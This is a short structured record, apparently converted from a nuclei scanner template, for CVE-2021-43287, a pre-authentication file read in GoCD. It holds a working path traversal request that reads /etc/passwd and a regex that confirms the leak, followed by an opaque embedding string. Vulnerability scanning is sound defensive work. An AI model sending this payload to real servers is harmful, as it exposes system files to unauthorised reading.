# Slot: 713ffbbfcdfc1a1f
## Domain
security/nuclei/high

## Invariant
Pre-Auth Takeover of Build Pipelines in GoCD

## Context
tags: cve2021, cve, go, lfi, gocd, thoughtworks, vkev, vuln
cwe: CWE-200
provenance: nuclei-templates/http/cves/2021/CVE-2021-43287.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/go/add-on/business-continuity/api/plugin?folderName=&pluginName=../../../etc/passwd']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
9PIB+Anr+wjx+wXtD//9Afn+/AcK/w3y+gYD7ALNAwH8Dgv68v37CQUF8fwF/vz49wIU//b++fYMDfn/DgTUFwMKAe7yDfkC/AoOEfkFC/T4DvwF7wXuFhz/9PYaDO8JF/39f+sB8PwRDvbsCPwK/hTpFf4G//UCBvcQ+gYAAxjxB/wI8/0PCAEDCAcIDQLt/Ar1DQf4DhoD/v3+BA35Bwj57iT94fwH+fj9+gP3/PfwBv0d8/PwBQ7t7wL+B+II7AUK+f/0APcZCfkG3vT+8f4BA/4MDuED8hQD+fES9p/99AAG9fz0+gcMF/Lx9QQN8fEM9/j66AMLLfgG+PULC9oVBQYLCwn3AQbfFfbvFQoCGQoGCwvu9v37+xUC6/EK+gICF/MCFvsNDxDnBf0EBfD1/gcaAgUb+QD++fQJ/6gGFgb/CBvq8gj8DPn8+Aoi9Pvz9AM8Af/7+A4GC/sGD/kHDv4CAvYAAgsLEO0K7Qf4Cvb7+AkIEO36/vcDEA8C

## Metadata
- source: marked
- severity: high
